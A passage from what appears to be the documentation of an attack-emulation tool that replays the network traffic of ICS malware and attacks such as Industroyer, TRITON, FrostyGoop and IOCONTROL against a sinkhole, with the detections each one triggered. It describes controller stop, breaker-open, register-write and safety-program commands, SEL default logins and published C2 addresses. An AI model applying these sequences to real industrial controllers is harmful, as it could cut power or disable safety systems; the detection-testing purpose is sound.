- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_dnp3.log`)

### T1692.001-INDUSTROYER - Unauthorized Message: Command Message (Industroyer)

Industroyer (also CRASHOVERRIDE), the malware that cut part of Kyiv's power on 17 December 2016, simulated by its network traffic; no malware is involved. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. One technique with the three methods we can send to one host over TCP, as one firewall may know one of them and another firewall another (what is left out is named below):

1. **IEC 104, TCP 2404.** STARTDT, then outputs 10 to 15 of station 1 searched with single commands (type 45), each selected (0x81) and executed (0x01); 12 does not exist and is refused. The ones found are switched on and off, twice. The S-frame between select and execute acknowledges one frame more than was received, as published. 0.25 s between outputs.
2. **IEC 61850, TCP 102.** The relay's domains and names listed over MMS, every switch's control model and position read, and an order to open written to each `CSWIn$CO$Pos$Oper`.
3. **The backdoor's check-in, TCP 3128.** Through a web proxy: CONNECT and a POST in the tunnel, with the backdoor's user agent, naming port 443 of its two published control servers, `5.39.218[.]152` and `93.115.27[.]57`.

**The two addresses are text.** They stand in the CONNECT line and the Host header, and nothing looks them up or connects to them: every connection goes to `sinkhole.signalbench.sigre.xyz:3128`, or to the Voltron peer, whose own proxy answers and connects nowhere. That proxy, like the sinkhole's, takes a CONNECT to these two addresses and to names under `.invalid` on port 443, and refuses any other with 403. A transparent proxy on the way could still go by the text. So a CONNECT to `ot-lab.invalid`, a name that cannot exist, goes first, and each address is sent only while nothing but SignalBench's own page has answered; otherwise the result is `[PARTIAL]` and says that it was not sent. The check-in's content is a made-up victim ID in clear, where the malware's is encrypted.

Not simulated: its IEC 101 module (a serial line), its OPC DA module, and its denial-of-service tool for Siemens SIPROTEC relays, whose one packet is a working exploit.

It puts nothing back, as the malware does not: the outputs end off and the switches open, on the sinkhole's or the peer's emulation, for this connection only.

What a defender sees: select and execute of one output after another on 2404; an MMS client on 102 that lists every name and then writes to every switch; CONNECT to either address on 3128. Seen with the reference script on a Palo Alto firewall: 92546 IEC-60870-5-104 Traffic Detection; 31670 ICCP COTP Connection Attempt, 31671 ICCP Unauthorized COTP Connection Established and App-ID mms-ics-write; 14984 Suspicious HTTP Evasion Found, for a CONNECT that names one of the two addresses. Nothing was reported under the name Industroyer.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_industroyer.log`)

### T1692.001-INDUSTROYER2 - Unauthorized Message: Command Message (Industroyer2)

Industroyer2, the malware made for a Ukrainian power company in April 2022, simulated by its network traffic; no malware is involved. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. Two connections to `sinkhole.signalbench.sigre.xyz:2404` at the same time, one for each station:

1. TESTFR, STARTDT and an interrogation (type 100) of the station.
2. A double command (type 46) without a select, order 0x05 (off, short pulse), to one breaker every 3 seconds: 16 on station 1 (1250 to 1265) and 8 on station 2 (1101 to 1108), in the order of the malware's configuration.
3. The connection closed after the last one, with no STOPDT.

It takes 48 seconds, and puts nothing back: the breakers are the emulation's, for this connection only. The published configuration has a third station, 44 commands over 132 seconds; it is not sent, as the sinkhole closes a connection after 120 seconds.

What a defender sees: an interrogation and then opening commands to one breaker after another, 3 seconds apart, on two connections at once. Seen with the reference script on a Palo Alto firewall: 92546 IEC-60870-5-104 Traffic Detection; no alert for the breaker commands, which the traffic log named by App-ID as 104asdu-process-control-type46.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_industroyer2.log`)

### T1692.001-COSMICENERGY - Unauthorized Message: Command Message (COSMICENERGY)

LIGHTWORK, the IEC 104 part of the COSMICENERGY malware that Mandiant published in May 2023, simulated by its network traffic; no malware is involved. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. Two connections to `sinkhole.signalbench.sigre.xyz:2404`, one after the other, the first switching on and the second off:

1. STARTDT and an interrogation (type 100) of station 1, then 5 seconds.
2. Single commands (type 45) without a select to outputs 34, 84, 134, 184, 234, 284, 334 and 384, 0.25 s apart.
3. A clock synchronisation (type 103) to this host's time.

It puts nothing back beyond what the malware does: the second run leaves the outputs off, and the clock is the emulation's.

What a defender sees: the same eight outputs, 50 apart, commanded without a select, then a clock synchronisation, twice. Seen with the reference script on a Palo Alto firewall: 92546 IEC-60870-5-104 Traffic Detection; no alert for the commands.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_cosmicenergy.log`)

### T1692.001-ENIP - Unauthorized Message: Command Message (EtherNet/IP)

EtherNet/IP carries CIP, the protocol of Rockwell Automation's controllers. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. One connection to the sinkhole, which answers as a ControlLogix on `sinkhole.signalbench.sigre.xyz:44818`, 0.5 s between commands:

1. ListIdentity, RegisterSession, and Get Attributes All (0x01) of the identity object.
2. Read Tag (0x4C) of the tag `OTLAB_SP`, and Write Tag (0x4D) of 1 to it.
3. Stop (0x07) of class 0x8E, the controller's mode; the tag read again; Start (0x06).
4. Reset (0x05) of the identity object.
5. The tag written back to what it was, and read. UnRegisterSession.

If an answer is lost after the write, the tag is written back all the same, and the controller started if its start was not confirmed. The result is then `[PARTIAL]` or failed, and names what may be left changed.

What a defender sees: CIP Stop, Start and Reset, and Write Tag, from a host that is not an engineering workstation. Seen with the reference script on a Palo Alto firewall: no alert; the traffic log named the commands by App-ID as cip-ethernet-ip-run.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_enip.log`)

### T1692.001-PCOM - Unauthorized Message: Command Message (PCOM)

PCOM is the protocol of Unitronics controllers, many of which run pumps and tanks in water plants. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. One connection to the sinkhole, which answers as a Vision V570 on `sinkhole.signalbench.sigre.xyz:20256`, 0.5 s between commands:

1. ID (the model), UG (the unit number), and the binary request 0x0C for the controller's name.
2. RW: integers MI 0 to 9 read. SW: 1 written to MI 0.
3. CCS: the controller stopped. CCR: started.
4. MI 0 written back to what it was, and read.

If an answer is lost after the write, what was changed is put back as T1692.001-ENIP does it.

What a defender sees: PCOM from a host that is not the engineering workstation or the operator panel, above all CCS and SW. Seen with the reference script on a Palo Alto firewall: no alert; the traffic log had it as unknown-tcp.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_pcom.log`)

### T0846-MODBUS - Remote System Discovery (Modbus TCP)

What answers behind one Modbus address. ATT&CK for ICS T0846 Remote System Discovery, Discovery. 27 connections to `sinkhole.signalbench.sigre.xyz:502`, one after another:

1. Read Holding Registers (FC 03) of register 0, sent to every unit number from 1 to 254, 20 ms apart, with a new connection every ten: the units behind a gateway.
2. On one more connection, registers 20000 to 20007 and functions 100 to 107 of unit 1, one request each. None of them exists, and each refusal says which it was: exception 02 for the address, 01 for the function.

Nothing is written. The result counts the units that answered, and the refusals.

What a defender sees: one read sent to one unit number after another, 26 connections within seconds, then a run of exceptions. Seen with the reference script on a Palo Alto firewall: 40171 Modbus Register Dictionary Brute-force Attack for the sweep (10 or more reads in 3 seconds), 31667 Modbus Read Request and 96227 Modbus Read Holding Registers.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t0846_modbus.log`)

### T0816-MODBUS - Device Restart/Shutdown (Modbus TCP)

The Modbus requests that restart a device's communications or take it off the line. ATT&CK for ICS T0816 Device Restart/Shutdown, Inhibit Response Function. One connection to `sinkhole.signalbench.sigre.xyz:502`, 0.5 s between commands:

1. Coils 0 to 7 and registers 0 and 1 read, to put them back later.
2. Read Device Identification (FC 2B/0E) and Report Server ID (FC 11).
3. Diagnostics (FC 08): clear counters (000A) and restart communications (0001).
4. Coil 1, register 1, coils 0 to 7 and registers 0 and 1 written, one request for each of the four write functions (FC 05, 06, 0F, 10).
5. Registers 20000 to 20007 and functions 100 to 107 asked for, none of which exists.
6. Force listen-only mode (FC 08/0004), and a read sent right behind it. A device that obeys answers neither, and then the result is `[PARTIAL]` or failed, as the device may be off the line. The sinkhole refuses it (exception 01) and still answers the read.
7. The coils and registers written back and read.

What a defender sees: function 08 with sub-function 0001, 0004 or 000A, from any host. Seen with the reference script on a Palo Alto firewall: 31650 Modbus Communications Power Cycle (restart communications), 31651 Modbus Server Information Fetch, 31649 Modbus Device Identification Read, 31667 Modbus Read Request, 31668 Modbus Write Request, 96227 Modbus Read Holding Registers and 96407 Modbus Multiple Requests; no alert for clear counters or force listen-only mode.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t0816_modbus.log`)

### T0858-CYBERAV3NGERS - Change Operating Mode (CyberAv3ngers)

The CyberAv3ngers group's attack on Unitronics controllers in water plants, November 2023 (CISA advisory AA23-335A), simulated by network traffic. ATT&CK for ICS T0858 Change Operating Mode, Execution. One connection to `sinkhole.signalbench.sigre.xyz:20256`: the commands 1 to 3 of T1692.001-PCOM, byte for byte the same.

CISA named the port and what was done, not the commands sent: these are the protocol's own. Like the attack it does not put the integer back; it is the emulation's, for this connection only.

What a defender sees: TCP 20256 reached from outside the control network at all, and on it a controller identified, written, stopped and started within seconds. Seen with the reference script on a Palo Alto firewall: no alert; the traffic log had it as unknown-tcp.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t0858_cyberav3ngers.log`)

### T0836-FROSTYGOOP - Modify Parameter (FrostyGoop)

FrostyGoop, the malware that left some 600 apartment buildings in Lviv, Ukraine, without heating in January 2024, simulated by the Modbus traffic Dragos published of it; no malware is involved. ATT&CK for ICS T0836 Modify Parameter, Impair Process Control. Four connections to `sinkhole.signalbench.sigre.xyz:502`, 1 s apart, each with one request, transaction number 1 and unit 254:

1. FC 03: 5 registers read at 53370.
2. FC 03: 10 registers read at 53760.
3. FC 06: 0 written to register 53882.
4. FC 10: ten registers written at 54272. Their values were not published; 1 to 10 are SignalBench's.

It puts nothing back, as the malware puts nothing back: the registers are the emulation's, for one connection only.

What a defender sees: Modbus to unit 254, a new connection with transaction number 1 for every request, and writes to these registers. Seen with the reference script on a Palo Alto firewall: 31667 Modbus Read Request and 96227 Modbus Read Holding Registers for the first read, 31668 Modbus Write Request for the write to 53882. Nothing was reported under the name FrostyGoop.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t0836_frostygoop.log`)

### T1692.001-FORESCOUT - Unauthorized Message: Command Message (Forescout decoy)

The attack that Forescout saw on its decoy controller in February 2025 and published, repeated. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. 26 connections to `sinkhole.signalbench.sigre.xyz:502` (27 when the reads fail on the last of them), then one to `s7.signalbench.sigre.xyz:102`:

1. Input register 0 read (FC 04, transaction number 8448), the device identification (FC 2B/0E, transaction number 17506) and holding register 0 (FC 03).
2. Register 0 of every unit number from 1 to 254, the transaction number equal to the unit, a new connection every ten. The attack took seven minutes over this; here it takes seconds.
3. 100 registers read at 1, 10 and 100.
4. Coil 200 switched on, coil 1 off and on (FC 05), 0.5 s apart.
5. Over S7comm: SZL 0x001C, the controller's type and station, and SZL 0x0424, its operating mode.

Each of the reads, the coils and S7 is tried whatever became of the others; if one fails the result begins with `[PARTIAL]` and names it. Nothing is put back: the coils are the emulation's, for one connection only.

What a defender sees: transaction numbers 8448 and 17506, a sweep of the unit numbers, coils written by a host that is no SCADA master, and S7comm from the same host. Seen with the reference script on a Palo Alto firewall: 40171 Modbus Register Dictionary Brute-force Attack (the sweep, 10 or more reads in 3 seconds), 31649 Modbus Device Identification Read, 31667 Modbus Read Request, 31668 Modbus Write Request, 96227 Modbus Read Holding Registers and 96407 Modbus Multiple Requests; for the connection to 102, 31670 ICCP COTP Connection Attempt and 31671 ICCP Unauthorized COTP Connection Established.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed, for both services (default: `sinkhole.signalbench.sigre.xyz`; S7comm goes to `s7.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_forescout.log`)

### T0858-POLAND - Change Operating Mode (Poland 2025)

The attack on Poland's energy sites in December 2025, simulated by the network traffic CERT Polska described. ATT&CK for ICS T0858 Change Operating Mode, Execution. To `s7.signalbench.sigre.xyz`:

1. A sweep of the eight TCP ports the report names, 50 ms apart: 102, 502, 11740, 554, 3389, 5900, 80 and 443. Each is opened and closed with nothing sent. The result names the ports that opened, with this host's port for each, and those that did not: the sinkhole listens on six of them, not on 11740 and 554, and a Voltron peer usually on 102 alone. No other port is ever tried.
2. S7comm on 102: SZL 0x001C, the controller's type and station, then PLC STOP.

No bytes were published: the STOP is the ordinary S7 one. Like the attack it does not start the controller again; the STOP is the emulation's, for one connection only.

What a defender sees: one host at 102, 502, 11740, 554, 3389, 5900, 80 and 443 of a target within a second, then a PLC STOP (job 0x29). Seen with the reference script on a Palo Alto firewall: 31670 ICCP COTP Connection Attempt and 31671 ICCP Unauthorized COTP Connection Established, for the connection to 102; no alert for the STOP, which the traffic log named by App-ID as siemens-s7-stop.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `s7.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t0858_poland.log`)

### T1110.001-S7 - Brute Force: Password Guessing (S7comm)

An Enterprise technique (T1110.001 Password Guessing, Credential Access; ATT&CK for ICS has none for it), so `run` and `category credential_access` find it without `--matrix`. The guard and all that is said above of the ICS techniques hold for it too. It guesses the password of a Siemens S7-300/400 as public tools do: 60 connections to `s7.signalbench.sigre.xyz:102`, 20 ms apart, each with a COTP Connection Request, Setup Communication and one password request (userdata, function group 5, subfunction 1).

The passwords, `OTLAB000` to `OTLAB059`, are made up, and each is hidden the way the protocol hides it. The sinkhole refuses every one with 0xD602, wrong password. The technique stops at the first connection that fails, and says how many were refused before it. It changes nothing.

What a defender sees: many short connections to 102 from one host, each with a password request answered with 0xD602. Seen with the reference script on a Palo Alto firewall: 40037 SCADA ICCP COTP Connection Brute Force Attack (10 or more connections in 60 seconds), 40176 ISF Siemens S7 Bruteforce Detection (50 or more in 10 seconds), and for the connections 31670 ICCP COTP Connection Attempt, 31671 ICCP Unauthorized COTP Connection Established and 96500 ISF Siemens S7 Authentication Attempt.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `s7.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1110_001_s7.log`)

### T0888-WEB - Remote System Information Discovery (controller web pages)

Many controllers tell what they are on web pages of their own. ATT&CK for ICS T0888 Remote System Information Discovery, Discovery. 23 pages, each with a GET in a connection of its own to `sinkhole.signalbench.sigre.xyz:80`, 0.2 s apart; they are the paths that the NSA's ELITEWOLF rules look for:

1. 16 of a Rockwell controller: eleven of `/rokform/advancedDiags?pagereq=` (TCP, UDP, routes, memory, ARP and more), its system data, chassis and module, `/chassisWho.asp` and `/css/radevice.css`.
2. 5 of an SEL device: `/home.sel`, `/default.sel`, `/errors/err401.sel`, `/scripts/dScripts.sel` and `/css/sel.css`.
3. 2 of a Siemens S7-1200: `/Images/CPU1200/otlab.gif`, which does not exist, and `/CSS/S7Web.css`.

The Host header names the product: `rockwell`, `sel-relay` or `s7web` under `signalbench.sigre.xyz`. SignalBench connects to the sinkhole's address and does not look these names up. A page that is not answered does not stop the next. An answer counts only with what the sinkhole's page has in it, so a firewall's block page does not; if one is missing the result names its path.

What a defender sees: `/rokform/`, `/chassisWho.asp` and `.sel` pages asked for by a host that is no engineering workstation, one after another. Seen with the reference script on a Palo Alto firewall: no threat alert. For SignalBench's own the traffic log has App-ID web-browsing, and the URL log the addresses of 19 of its 23 pages: not those of the three style sheets and of `/scripts/dScripts.sel`.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t0888_web.log`)

### T1692.001-TRISTATION - Unauthorized Message: Command Message (TriStation)

TriStation is the protocol of Triconex safety controllers, which shut a plant down when something goes wrong. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. It is UDP, so it is marked **[VOLTRON-ONLY]**: it goes from one SignalBench host to another and never to the sinkhole.

`signalbench voltron run --server <hive> -t T1692.001-TRISTATION -a <attacker> -v <victim>`

One flow to UDP 1502 of the victim, which answers in the controller's place, 0.5 s between commands:

1. Connection request; the control program's status (0x13), attach (0x0D), the chassis status (0x18).
2. A download change: start (0x01), allocate a program (0x37), end (0x0B). Where a program would be is the text "OTLAB-TEST: this is not a program". The status again.
3. Halt the program (0x15), run it (0x14).

The victim's controller answers each command with the code that the public dissector of the protocol gives for it; it drops what it is sent and keeps nothing after the run. A datagram that is not answered is sent up to three times. If the answer to the halt is lost, the program is run all the same, and if that is not confirmed either the result says so. The download change is not taken back.

What a defender sees: TriStation from a host that is not the safety system's engineering workstation, above all a download change, halt or run. Seen with the reference script on a Palo Alto firewall: no alert; the traffic log named it by App-ID as tristation-run-program.

Parameters:
- `target_host`: refused beside `--victim`; there is no other way to name the target, so leave it out
- `timeout_ms`: how long each reply may take, at most 2 s for one try (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_tristation.log`)

### T1692.001-TRITON - Unauthorized Message: Command Message (TRITON)

TRITON, the malware found in the safety controllers of a petrochemical plant in 2017, simulated by its network traffic; no malware is involved. ATT&CK for ICS T1692.001 Command Message, Impair Process Control. **[VOLTRON-ONLY]**, as T1692.001-TRISTATION is:

`signalbench voltron run --server <hive> -t T1692.001-TRITON -a <attacker> -v <victim>`

The datagrams are those of T1692.001-TRISTATION, byte for byte the same. TRITON connected, read the status and made a download change; the frames follow the public work on it. Two things differ from the malware: the program is plain text, and halt and run come at the end, which the malware could send but was not seen to use. If an answer is lost it stops there. Like the attack it puts nothing back.

What a defender sees: as T1692.001-TRISTATION. Seen with the reference script on a Palo Alto firewall: no alert; App-ID tristation-run-program.

Parameters:
- `target_host`: refused beside `--victim`; there is no other way to name the target, so leave it out
- `timeout_ms`: how long each reply may take, at most 2 s for one try (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1692_001_triton.log`)

### T1694.001-SEL - Insecure Credentials: Default Credentials (SEL FTP and Telnet)

SEL's devices guard substations and power lines, and their manuals print the passwords they are delivered with. ATT&CK for ICS T1694.001 Default Credentials, Lateral Movement (once T0812). Two connections to the sinkhole, which answers as an SEL-2032 communications processor on `sinkhole.signalbench.sigre.xyz`:

1. FTP, port 21, a line every 0.2 s: USER and PASS for FTPUSER and for ACC, USER 2AC, CWD /SEL-2701, RETR of SET_DNP1.TXT, DNPMAP.TXT and ERR.TXT, STOR of the first two, QUIT.
2. Telnet, port 23, a word every 0.5 s: ACC (access level 1), CAL (calibration access), QUIT. The answer is read to its end.

No file goes over: the device answers every RETR and STOR with 425, no data connection, and SignalBench opens none. Each connection is tried whatever became of the other.

What a defender sees: a login as FTPUSER, ACC or 2AC, settings files by those names, and CAL on port 23. Seen with the reference script on a Palo Alto firewall: 56550 and 56551 Non-RFC Compliant TELNET Traffic on Port 23 for the Telnet connection; nothing for FTP.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1694_001_sel.log`)

### T1071.005-MQTT - Application Layer Protocol: Publish/Subscribe Protocols (MQTT)

An Enterprise technique (T1071.005 Publish/Subscribe Protocols, Command and Control), so `run` and `category command_and_control` find it without `--matrix`; it goes through the same guard. MQTT is how sensors, gateways and building systems report to a broker. One connection to `sinkhole.signalbench.sigre.xyz:1883`, in clear text and without a password:

1. CONNECT as `ot-lab-check`, SUBSCRIBE to `ot-lab/check`, and the broker's message on it received.
2. PUBLISH of the text "SignalBench T1071.005-MQTT" on `signalbench/test`, a ping, whose answer shows that it arrived, and DISCONNECT.

The sinkhole's broker lets in two clients only, `ot-lab-check` and IOCONTROL's own login (below), refuses any other with return code 5 (not authorised), and passes no message on to anyone.

What a defender sees: MQTT to a broker that is not the site's own. Seen with the reference script on a Palo Alto firewall: no threat alert (the script sends this session first in its simulation of IOCONTROL); App-ID mqtt-disconnect for SignalBench's own.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1071_005_mqtt.log`)

### T1071.005-IOCONTROL - Application Layer Protocol: Publish/Subscribe Protocols (IOCONTROL)

IOCONTROL, the CyberAv3ngers group's malware for fuel pumps, routers and controllers, simulated by the MQTT traffic Claroty published of it in December 2024; no malware is involved. An Enterprise technique, as T1071.005-MQTT. One connection to `sinkhole.signalbench.sigre.xyz:1883`:

1. CONNECT with the published client number, 855958ce-6483-4953-8c18-3f9625d88c27, and the name and password the malware cuts from it.
2. A hello in JSON published on `<number>/hello`, with the malware's field names and a host that does not exist.
3. SUBSCRIBE to `<number>/push`. The sinkhole's broker sends the malware's orders 0 (tell about the host) and 1 (check that commands run).
4. Each is answered on `<number>/output` with text made up beforehand, 0.5 s apart; then a ping and DISCONNECT.

**No order is ever run**, whatever it says: it is shown in the result and that is all. The malware spoke TLS on 8883; this is clear text on 1883, so that a firewall can read it.

What a defender sees: an MQTT client whose number is a UUID, with characters 3 to 8 of it as the name and 13 to 30 as the password, and the topics `/hello`, `/push` and `/output` under it. Seen with the reference script on a Palo Alto firewall: no threat alert; App-ID mqtt-disconnect for SignalBench's own.

Parameters:
- `target_host`: the sinkhole's name, the only host allowed (default: `sinkhole.signalbench.sigre.xyz`)
- `timeout_ms`: how long the connection, each send and each reply may take (default: `3000`)
- `log_file`: the log (default: `/tmp/signalbench_t1071_005_iocontrol.log`)

### Voltron: the ICS device role

Without `-v` the attacker goes to the sinkhole, as standalone (`signalbench voltron run --server <hive> -t T0858-S7 -a <attacker>`). Naming a victim is the explicit choice to attack that peer:

`signalbench voltron run --server <hive> -t T0858-S7 -a <attacker> -v <victim>` makes two of your own endpoints prove an internal IT-to-OT path: the VICTIM answers as the sinkhole does -- as an S7-300 CPU 315-2 PN/DP for an `-S7` technique, a Modicon M580 for a `-MODBUS` one, and for each of the others the device its section names -- and the ATTACKER runs the technique against the victim's address. No real controller is involved, and the traffic is what an attacker on the IT network would send to one, on the wire between the two hosts, for the network and endpoint sensors there to see.

**Nothing is sent until the victim's device has confirmed the connection.** A host can forward 102 or 502 to other equipment in its kernel (an OT gateway, a jump host or a container host with an iptables or nftables DNAT rule for the port): the attacker's connection is rewritten before it reaches the device, which listens there all the same. So the attacker connects and waits, silent, until the victim's device has said, over the authenticated control channel, that it accepted that very connection: from the attacker's address and port, on the address and port the attacker reached. Only then does the technique begin. No word of it within 10 seconds, or word of another connection, and the attacker closes the connection with nothing sent, the technique fails, and the verdict is NOT PROVEN with the reason. No parameter, `--force`, `--config` or environment variable turns this off. What the reason says, after "the attacker sent no request: ":

- "NO REQUEST WAS SENT to 10.0.0.2:102: the connection opened, but the victim's device did not confirm within 10.0 s that it accepted it (from 10.0.0.1:40312)": the port leads somewhere else (check the NAT rules, `iptables -t nat -S` and `nft list ruleset`, on the victim, on the attacker and on the path between them); or the device refused the connection, as it came from another address than the one the server sees the attacker at (an attacker with a second interface, or source NAT on the way): the victim's report then lists it ("refused 1: 10.2.0.5:40312 (not the attacker's address)"); or a client had lost its connection to the server.
- "the victim's device accepted another connection": it came with another address or port, as NAT on the way gives it.
- "the victim's device accepted its connection (...), but the attacker did not hear of that within 10 s": no port leads elsewhere; a client had lost its connection to the server. Run it again.

What still reaches the equipment behind such a rule is the bare TCP connection, opened and closed with no byte in it; it may log that. A forwarder that is a program holds the port itself, so the device cannot bind it and falls back to 10102 / 5020, where the attacker is sent.

**The server and both clients must be 1.11.1 or later for this.** The server refuses a dispatch with a victim, before either end is told anything, when one of the two clients cannot confirm a connection. An attacker whose server passes no confirmation on hears none, so it sends nothing.

The server likewise refuses a technique that one of the two clients does not know, and names that client; nothing is sent. SignalBench 1.8.7 and earlier cannot join such a hive at all.

- **The device answers as the sinkhole does, reply for reply.** It is a port of the sinkhole responder's S7comm and Modbus answers (the same identity: 6ES7 315-2EH14-0AB0, firmware V3.2.7, serial S C-E6U582172011, memory card MMC 2E95C7D4, station SIMATIC 300(1); BME P58 2040 v2.7, project "Project", Unity Pro V13.1), with the same per-connection CPU (what the attacker writes, stops or downloads is its connection's alone) and the same plant values (a function of the time alone, so at one moment the device and the sinkhole read the same). Golden tests compare every reply to every request the 19 S7 and Modbus techniques send with the responder's own bytes (and the responder's answers to block numbers past 65535, which name no block). One difference: the CPU has been in RUN for 2 to 40 days (drawn once per client process) when its first device starts -- the sinkhole's since the sinkhole started -- so the diagnostic buffer's start-up entries (SZL 0x00A0, 0x0124) never date the CPU's start to the moment the attacker connected.
- **The order.** The hive dispatches an ICS technique only when both ends are connected to it (a victim that left or timed out is refused, never sent to at its last address), and the victim first, telling it the attacker's address (as the hive sees the attacker's control connection) and its own as the hive sees it. The victim's device binds its own address on the hive's network (the local address of its control connection, never 0.0.0.0), then says it listens (`technique.ready`, with the address and port); only then is the attacker dispatched, with the victim's address and that port. There is no race and no retry: the attacker connects to a listener that is already there. The device then says which connection it accepted (`technique.accepted`, its source and the address it came in on), the hive passes that on, from the dispatch's own victim only and only for a connection from the attacker's address to where the device listens, and the attacker begins. A client that loses the hive at that moment says it, or hears it, when it is back within the 10 seconds.
- **One target.** A dispatch with a victim whose parameters name a `target_host` is refused, by `voltron run` and by the hive: two targets are named, and nothing is run.
- **A security agent on a host can replace addresses too.** On hosts with the Cortex XDR agent inbound TCP connections were seen to reach the program from the host's own address, most probably passed on by the agent's API security process, `cned`, which listens on TCP 18000 of that address. TCP 21, TCP 443 and UDP were left alone. On the server's host this makes every client reach the server from one address, so each dispatch to a peer is refused. On the victim's host the device refuses each connection that was passed on so, as it does not come from the attacker's address: nothing is sent on it, and the run is NOT PROVEN (of T1694.001-SEL the FTP part, on port 21, still goes through). Runs against the sinkhole are not affected. For the server's host there is a way round, which needs no change to the agent: pass port 443 on to the server there, and let the clients join over it.

  ```bash
  sudo nft 'table ip signalbench { chain pre { type nat hook prerouting priority -110; ip saddr { <attacker>, <victim> } tcp dport 443 redirect to :16969; }; }'
  signalbench voltron client --server <server>:443     # on each client; one on the server's own host stays on 16969
  sudo nft delete table ip signalbench                 # on the server's host, afterwards
  ```

  With it T1692.001-TRISTATION and T1692.001-TRITON, which are UDP, run between two such hosts. The techniques over TCP still need a victim whose agent does not do this.
- **Two hosts, no NAT.** An ICS dispatch whose attacker and victim are one client, or two clients at one address, is refused: nothing would cross a network, and a device serving its own address would serve any process on it. The device does not listen when the attacker's address is its own, or when the hive sees the victim at another address than the one the device would listen on; and the hive dispatches the attacker only when the device's address is the victim's as the hive sees it -- with NAT between them the attacker would be sent to the NAT address, to whatever answers there, so the dispatch is NOT PROVEN ("the victim's device listens on 10.20.0.5:102, but the hive sees the victim as 192.0.2.7 (NAT between them?) ...") and the attacker never goes. NAT between the attacker and the victim, a source NAT included, makes the two ends name different connections: nothing is sent (above). So does an attacker with two interfaces that reaches the victim from another address than the hive: its client must join the hive from the address it reaches the victim from (at the hive's address on the victim's network, if it has one). Nor is an attacker sent that would not go to the port the device listens on (below).
- **Several connections.** A technique may open more than one (T1692.001-IEC104: three, on 2404 or the fallback 12404; T1692.001-INDUSTROYER2 and -COSMICENERGY: two; T0836-FROSTYGOOP: four; T0846-MODBUS: 27; T0888-WEB: 23; T1110.001-S7: 60), or go to several services (T1694.001-SEL: one to FTP, one to Telnet; T1692.001-INDUSTROYER: IEC 104 on 2404, MMS on 102 or its fallback 10103, and three connections to a proxy on 3128 or 13128; T1692.001-FORESCOUT: 26 to Modbus, or 27 when its reads fail, and one to S7comm). T0858-POLAND's sweep also opens and closes a connection to each of the victim's other seven ports, whatever listens there, and sends nothing on them; the device serves two connections on 102, the sweep's and the session. The device then listens until it has served as many as the technique declares, 180 s at most, and tells of each one it accepts; the attacker waits before the first byte of each connection until the device has named that very one, so word of another says nothing about it. After one that was not confirmed, the attacker opens no other to that service. After a Ctrl-C at its client it opens no other at all and sends nothing more, but for the requests that put back what it changed (the malware and the attacks put nothing back, as published), and its result says that it was stopped and how many requests had been answered by then; against the sinkhole too. One more than declared is refused. A device with several services listens on a port for each, and the hive ends it when the attacker has reported. FLOW PROVEN then 